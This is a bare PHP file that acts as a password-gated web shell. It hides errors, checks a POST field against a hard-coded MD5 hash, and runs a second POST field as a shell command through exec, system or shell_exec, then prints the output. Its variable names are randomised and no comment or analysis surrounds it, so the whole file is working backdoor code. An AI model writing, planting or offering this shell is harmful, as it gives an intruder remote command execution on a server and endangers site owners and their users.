<?php
@error_reporting(0);
@ini_set('display_errors', 0);


if (!isset($_POST['euN9voePL5X']) || md5($_POST['euN9voePL5X']) !== '098f6bcd4621d373cade4e832627b4f6') {
    die();
}

if (isset($_POST['_yrpfn96'])) {
    if (function_exists('exec')) { exec($_POST['_yrpfn96'], $_xon6ko8h86rs); $aGk17o = implode("\n", $_xon6ko8h86rs); }
    else if (function_exists('system')) { ob_start(); system($_POST['_yrpfn96']); $aGk17o = ob_get_clean(); }
    else if (function_exists('shell_exec')) { $aGk17o = shell_exec($_POST['_yrpfn96']); }
    echo $aGk17o;
}

?>